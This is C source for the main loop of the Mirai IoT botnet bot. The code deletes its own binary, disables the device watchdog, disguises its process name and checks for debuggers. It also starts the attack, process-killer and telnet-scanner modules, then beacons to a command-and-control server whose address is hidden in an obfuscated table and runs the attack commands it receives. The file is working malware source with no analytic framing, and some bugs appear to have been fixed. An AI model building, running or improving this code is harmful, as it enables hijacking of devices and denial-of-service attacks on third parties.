#define _GNU_SOURCE

#ifdef DEBUG
#include <stdio.h>
#endif
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <sys/prctl.h>
#include <sys/select.h>
#include <signal.h>
#include <fcntl.h>
#include <sys/ioctl.h>
#include <time.h>
#include <errno.h>
#include <string.h>
#include <poll.h>

#include "includes.h"
#include "table.h"
#include "rand.h"
#include "attack.h"
#include "killer.h"
#include "scanner.h"
#include "util.h"
#include "resolv.h"

static void anti_gdb_entry(int);
static void resolve_cnc_addr(void);
static void establish_connection(void);
static void teardown_connection(void);
static void ensure_single_instance(void);
static BOOL unlock_tbl_if_nodebug(char *);
static void handle_cnc_read(void);

struct sockaddr_in srv_addr;
int fd_ctrl = -1, fd_serv = -1;
BOOL pending_connection = FALSE;
ipv4_t LOCAL_ADDR;
static BOOL cnc_resolved = FALSE;
static volatile sig_atomic_t gdb_attached = 0;

#ifdef DEBUG
static void segv_handler(int sig, siginfo_t *si, void *unused)
{
    printf("Got SIGSEGV at address: 0x%lx\n", (long) si->si_addr);
    exit(EXIT_FAILURE);
}
#endif

int main(int argc, char **args)
{
    char *tbl_exec_succ;
    char name_buf[32];
    char id_buf[32];
    int name_buf_len;
    int tbl_exec_succ_len;
    int pgid, pings = 0;

    if (argc < 1 || args[0] == NULL)
        return 1;

#ifndef DEBUG
    sigset_t sigs;
    int wfd;

    // Delete self
    unlink(args[0]);

    // Signal based control flow
    sigemptyset(&sigs);
    sigaddset(&sigs, SIGINT);
    sigprocmask(SIG_BLOCK, &sigs, NULL);
    signal(SIGCHLD, SIG_IGN);
    signal(SIGTRAP, &anti_gdb_entry);

    // Prevent watchdog from rebooting device
    if ((wfd = open("/dev/watchdog", 2)) != -1 ||
        (wfd = open("/dev/misc/watchdog", 2)) != -1)
    {
        int one = 1;

        ioctl(wfd, 0x80045704, &one);
        close(wfd);
        wfd = 0;
    }
    chdir("/");
#endif

#ifdef DEBUG
    printf("DEBUG MODE YO\n");

    sleep(1);

    struct sigaction sa;

    memset(&sa, 0, sizeof (sa));
    sa.sa_flags = SA_SIGINFO;
    sigemptyset(&sa.sa_mask);
    sa.sa_sigaction = segv_handler;
    if (sigaction(SIGSEGV, &sa, NULL) == -1)
        perror("sigaction");

    memset(&sa, 0, sizeof (sa));
    sa.sa_flags = SA_SIGINFO;
    sigemptyset(&sa.sa_mask);
    sa.sa_sigaction = segv_handler;
    if (sigaction(SIGBUS, &sa, NULL) == -1)
        perror("sigaction");
#endif

    LOCAL_ADDR = util_local_addr();

    memset(&srv_addr, 0, sizeof (srv_addr));
    srv_addr.sin_family = AF_INET;
    /* Fail-closed default until resolve_cnc_addr() succeeds. */
    srv_addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    srv_addr.sin_port = htons((uint16_t)MIRAI_CNC_PORT);

#ifdef DEBUG
    unlock_tbl_if_nodebug(args[0]);
#else
    if (unlock_tbl_if_nodebug(args[0]))
        raise(SIGTRAP);
#endif
    resolve_cnc_addr();

    ensure_single_instance();

    rand_init();

    util_zero(id_buf, sizeof (id_buf));
    if (argc == 2 && args[1] != NULL && util_strlen(args[1]) < (int)sizeof (id_buf))
    {
        util_strcpy(id_buf, args[1]);
        util_zero(args[1], util_strlen(args[1]));
    }

    /* Hide argv0 without writing past the original argv[0] storage. */
    name_buf_len = ((rand_next() % 4) + 3) * 4;
    if (name_buf_len > util_strlen(args[0]))
        name_buf_len = util_strlen(args[0]);
    if (name_buf_len > (int)sizeof (name_buf) - 1)
        name_buf_len = (int)sizeof (name_buf) - 1;
    if (name_buf_len < 0)
        name_buf_len = 0;
    rand_alphastr((uint8_t *)name_buf, name_buf_len);
    name_buf[name_buf_len] = 0;
    if (name_buf_len > 0)
        memcpy(args[0], name_buf, (size_t)name_buf_len + 1);

    /* Hide process name (PR_SET_NAME is limited to 16 bytes including NUL). */
    name_buf_len = ((rand_next() % 6) + 3) * 4;
    if (name_buf_len > 15)
        name_buf_len = 15;
    rand_alphastr((uint8_t *)name_buf, name_buf_len);
    name_buf[name_buf_len] = 0;
    if (prctl(PR_SET_NAME, name_buf, 0, 0, 0) != 0)
    {
        /* non-fatal */
    }

    // Print out system exec
    table_unlock_val(TABLE_EXEC_SUCCESS);
    tbl_exec_succ = table_retrieve_val(TABLE_EXEC_SUCCESS, &tbl_exec_succ_len);
    if (tbl_exec_succ != NULL && tbl_exec_succ_len > 0)
        (void)!write(STDOUT, tbl_exec_succ, (size_t)tbl_exec_succ_len);
    (void)!write(STDOUT, "\n", 1);
    table_lock_val(TABLE_EXEC_SUCCESS);

#ifndef DEBUG
    if (fork() > 0)
        return 0;
    pgid = setsid();
    if (pgid < 0)
        pgid = getpid();
    close(STDIN);
    close(STDOUT);
    close(STDERR);
#else
    pgid = getpid();
#endif

    attack_init();
    killer_init();
#ifndef DEBUG
#ifdef MIRAI_TELNET
    scanner_init();
#endif
#endif

    while (TRUE)
    {
        fd_set fdsetrd, fdsetwr;
        struct timeval timeo;
        int mfd, nfds;

        if (fd_serv == -1)
        {
            establish_connection();
            if (fd_serv == -1)
            {
                sleep(1);
                continue;
            }
        }

        FD_ZERO(&fdsetrd);
        FD_ZERO(&fdsetwr);

        // Socket for accept()
        if (fd_ctrl != -1)
            FD_SET(fd_ctrl, &fdsetrd);

        if (pending_connection)
            FD_SET(fd_serv, &fdsetwr);
        else
            FD_SET(fd_serv, &fdsetrd);

        // Get maximum FD for select
        mfd = fd_serv;
        if (fd_ctrl > mfd)
            mfd = fd_ctrl;

        // Wait 10s in call to select()
        timeo.tv_usec = 0;
        timeo.tv_sec = 10;
        nfds = select(mfd + 1, &fdsetrd, &fdsetwr, NULL, &timeo);
        if (nfds == -1)
        {
#ifdef DEBUG
            printf("select() errno = %d\n", errno);
#endif
            if (errno != EINTR)
                sleep(1);
            continue;
        }
        else if (nfds == 0)
        {
            uint16_t len = 0;

            if (!pending_connection && (pings++ % 6 == 0))
                (void)send(fd_serv, &len, sizeof (len), MSG_NOSIGNAL);
        }

        // Check if we need to kill ourselves
        if (fd_ctrl != -1 && FD_ISSET(fd_ctrl, &fdsetrd))
        {
            struct sockaddr_in cli_addr;
            socklen_t cli_addr_len = sizeof (cli_addr);
            int afd;

            afd = accept(fd_ctrl, (struct sockaddr *)&cli_addr, &cli_addr_len);
            if (afd != -1)
                close(afd);

#ifdef DEBUG
            printf("[main] Detected newer instance running! Killing self\n");
#endif
#ifdef MIRAI_TELNET
            scanner_kill();
#endif
            killer_kill();
            attack_kill_all();
            if (pgid > 0)
                kill(-pgid, 9);
            exit(0);
        }

        // Check if CNC connection was established or timed out or errored
        if (pending_connection)
        {
            int err = 0;
            socklen_t err_len = sizeof (err);

            if (!FD_ISSET(fd_serv, &fdsetwr))
            {
#ifdef DEBUG
                printf("[main] Timed out while connecting to CNC\n");
#endif
                teardown_connection();
                continue;
            }

            pending_connection = FALSE;
            if (getsockopt(fd_serv, SOL_SOCKET, SO_ERROR, &err, &err_len) != 0)
                err = errno;
            if (err != 0)
            {
#ifdef DEBUG
                printf("[main] Error while connecting to CNC code=%d\n", err);
#endif
                teardown_connection();
                sleep((rand_next() % 10) + 1);
                continue;
            }
            else
            {
                static const uint8_t hdr[4] = {0x00, 0x00, 0x00, 0x01};
                uint8_t id_len = (uint8_t)util_strlen(id_buf);

                LOCAL_ADDR = util_local_addr();
                if (util_send_all(fd_serv, hdr, sizeof (hdr)) != 0 ||
                    util_send_all(fd_serv, &id_len, sizeof (id_len)) != 0 ||
                    (id_len > 0 && util_send_all(fd_serv, id_buf, id_len) != 0))
                {
                    teardown_connection();
                    continue;
                }
#ifdef DEBUG
                printf("[main] Connected to CNC. Local address = %d\n", LOCAL_ADDR);
#endif
            }
            continue;
        }
        else if (fd_serv != -1 && FD_ISSET(fd_serv, &fdsetrd))
        {
            handle_cnc_read();
        }
    }

    return 0;
}

static void anti_gdb_entry(int sig)
{
    (void)sig;
}

/* Read and validate one length-prefixed CNC frame. The length prefix and the
 * payload are peeked first so a partial frame never desynchronises the stream.
 * Only complete frames of at most sizeof(rdbuf) are passed to attack_parse(). */
static void handle_cnc_read(void)
{
    uint16_t rawlen;
    uint16_t len;
    char rdbuf[1024];
    int n;
    int got;
    char lenbuf[2];

    errno = 0;
    n = recv(fd_serv, &rawlen, sizeof (rawlen), MSG_NOSIGNAL | MSG_PEEK);
    if (n == -1)
    {
        if (errno == EAGAIN || errno == EWOULDBLOCK || errno == EINTR)
            return;
        teardown_connection();
        return;
    }
    if (n == 0)
    {
        teardown_connection();
        return;
    }
    if (n < (int)sizeof (rawlen))
        return;

    len = ntohs(rawlen);
    if (len == 0) /* ping frame: consume the 2-byte zero length only */
    {
        got = 0;
        while (got < (int)sizeof (lenbuf))
        {
            int r = recv(fd_serv, lenbuf + got, (size_t)((int)sizeof (lenbuf) - got), MSG_NOSIGNAL);
            if (r > 0)
                got += r;
            else if (r < 0 && errno == EINTR)
                continue;
            else if (r < 0 && (errno == EAGAIN || errno == EWOULDBLOCK))
                return;
            else
            {
                teardown_connection();
                return;
            }
        }
        return;
    }

    if (len > sizeof (rdbuf))
    {
        teardown_connection();
        return;
    }

    errno = 0;
    n = recv(fd_serv, rdbuf, len, MSG_NOSIGNAL | MSG_PEEK);
    if (n == -1)
    {
        if (errno == EAGAIN || errno == EWOULDBLOCK || errno == EINTR)
            return;
        teardown_connection();
        return;
    }
    if (n == 0)
    {
        teardown_connection();
        return;
    }
    if (n < (int)len)
        return; /* wait until the whole frame has arrived */

    /* Consume the 2-byte length prefix. */
    got = 0;
    while (got < (int)sizeof (lenbuf))
    {
        int r = recv(fd_serv, lenbuf + got, (size_t)((int)sizeof (lenbuf) - got), MSG_NOSIGNAL);
        if (r > 0)
            got += r;
        else if (r < 0 && errno == EINTR)
            continue;
        else
        {
            teardown_connection();
            return;
        }
    }

    /* Consume the frame payload; the peek above guaranteed it is buffered. */
    got = 0;
    while (got < (int)len)
    {
        int r = recv(fd_serv, rdbuf + got, (size_t)((int)len - got), MSG_NOSIGNAL);
        if (r > 0)
            got += r;
        else if (r < 0 && errno == EINTR)
            continue;
        else
        {
            teardown_connection();
            return;
        }
    }

#ifdef DEBUG
    printf("[main] Received %d bytes from CNC\n", (int)len);
#endif

    attack_parse(rdbuf, (int)len);
}

static void resolve_cnc_addr(void)
{
    struct resolv_entries *entries;
    struct in_addr in;
    char *host, *portval;
    int host_len = 0, port_len = 0;
    port_t port;

    cnc_resolved = FALSE;
    srv_addr.sin_family = AF_INET;

    table_unlock_val(TABLE_CNC_DOMAIN);
    host = table_retrieve_val(TABLE_CNC_DOMAIN, &host_len);
    if (host != NULL && host_len > 1)
    {
        if (inet_pton(AF_INET, host, &in) == 1)
        {
            srv_addr.sin_addr = in;
            cnc_resolved = TRUE;
        }
        else
        {
            entries = resolv_lookup(host);
            if (entries != NULL && entries->addrs_len > 0)
            {
                srv_addr.sin_addr.s_addr = entries->addrs[rand_next() % entries->addrs_len];
                cnc_resolved = TRUE;
            }
            resolv_entries_free(entries);
        }
    }
    table_lock_val(TABLE_CNC_DOMAIN);

    table_unlock_val(TABLE_CNC_PORT);
    portval = table_retrieve_val(TABLE_CNC_PORT, &port_len);
    if (portval != NULL && port_len >= (int)sizeof (port))
    {
        memcpy(&port, portval, sizeof (port));
        srv_addr.sin_port = port;
    }
    table_lock_val(TABLE_CNC_PORT);

    if (!cnc_resolved)
    {
#ifdef DEBUG
        printf("[main] Failed to resolve CNC address, staying on loopback fallback\n");
#endif
    }
#ifdef DEBUG
    printf("[main] Resolved domain\n");
#endif
}

static void establish_connection(void)
{
    int flags;

#ifdef DEBUG
    printf("[main] Attempting to connect to CNC\n");
#endif

    if (!cnc_resolved)
        resolve_cnc_addr();

    if ((fd_serv = socket(AF_INET, SOCK_STREAM, 0)) == -1)
    {
#ifdef DEBUG
        printf("[main] Failed to call socket(). Errno = %d\n", errno);
#endif
        return;
    }

    flags = fcntl(fd_serv, F_GETFL, 0);
    if (flags == -1)
        flags = 0;
    if (fcntl(fd_serv, F_SETFL, flags | O_NONBLOCK) == -1)
    {
        close(fd_serv);
        fd_serv = -1;
        return;
    }

    pending_connection = TRUE;
    if (connect(fd_serv, (struct sockaddr *)&srv_addr, sizeof (struct sockaddr_in)) == -1 &&
        errno != EINPROGRESS)
    {
        pending_connection = FALSE;
        close(fd_serv);
        fd_serv = -1;
    }
}

static void teardown_connection(void)
{
#ifdef DEBUG
    printf("[main] Tearing down connection to CNC!\n");
#endif

    pending_connection = FALSE;
    if (fd_serv != -1)
        close(fd_serv);
    fd_serv = -1;
    sleep(1);
}

static void ensure_single_instance(void)
{
    int attempt;

    for (attempt = 0; attempt < 3; attempt++)
    {
        struct sockaddr_in addr;
        int opt = 1;
        int flags;

        memset(&addr, 0, sizeof (addr));
        if ((fd_ctrl = socket(AF_INET, SOCK_STREAM, 0)) == -1)
        {
            fd_ctrl = -1;
            return;
        }
        (void)setsockopt(fd_ctrl, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof (opt));
        flags = fcntl(fd_ctrl, F_GETFL, 0);
        if (flags == -1)
            flags = 0;
        (void)fcntl(fd_ctrl, F_SETFL, flags | O_NONBLOCK);

        addr.sin_family = AF_INET;
        addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
        addr.sin_port = htons(SINGLE_INSTANCE_PORT);

        errno = 0;
        if (bind(fd_ctrl, (struct sockaddr *)&addr, sizeof (addr)) == 0)
        {
            if (listen(fd_ctrl, 1) == 0)
            {
#ifdef DEBUG
                printf("[main] We are the only process on this system!\n");
#endif
                return;
            }
            close(fd_ctrl);
            fd_ctrl = -1;
            continue;
        }

        /* Someone else owns the control port. Poke the existing instance and
         * let killer_kill_by_port() clear any stale holder. */
#ifdef DEBUG
        printf("[main] Another instance is already running (errno = %d)! Sending kill request...\r\n", errno);
#endif
        addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
        if (connect(fd_ctrl, (struct sockaddr *)&addr, sizeof (addr)) == -1)
        {
#ifdef DEBUG
            printf("[main] Failed to connect to fd_ctrl to request process termination\n");
#endif
        }
        close(fd_ctrl);
        fd_ctrl = -1;
        sleep(1);
        killer_kill_by_port(htons(SINGLE_INSTANCE_PORT));
    }

    fd_ctrl = -1;
}

static BOOL unlock_tbl_if_nodebug(char *argv0)
{
    /* "./dvrHelper" stored as pairs of swapped bytes. */
    static const char expected_obf[18] = {
        0x2f, 0x2e, 0x00, 0x76, 0x64, 0x00, 0x48, 0x72, 0x00,
        0x6c, 0x65, 0x00, 0x65, 0x70, 0x00, 0x00, 0x72, 0x00
    };
    char expected[13];
    size_t i, out = 0;

    for (i = 0; i + 1 < sizeof (expected_obf) && out + 2 <= sizeof (expected) - 1; i += 3)
    {
        expected[out++] = expected_obf[i + 1];
        expected[out++] = expected_obf[i];
    }
    expected[out] = '\0';

    /* table_init() must run deterministically on every build; the original
     * pointer-sum dispatch could select any function on 64-bit targets. */
    table_init();

#ifndef DEBUG
    return (argv0 != NULL && strcmp(argv0, expected) == 0) ? TRUE : FALSE;
#else
    return TRUE;
#endif
}
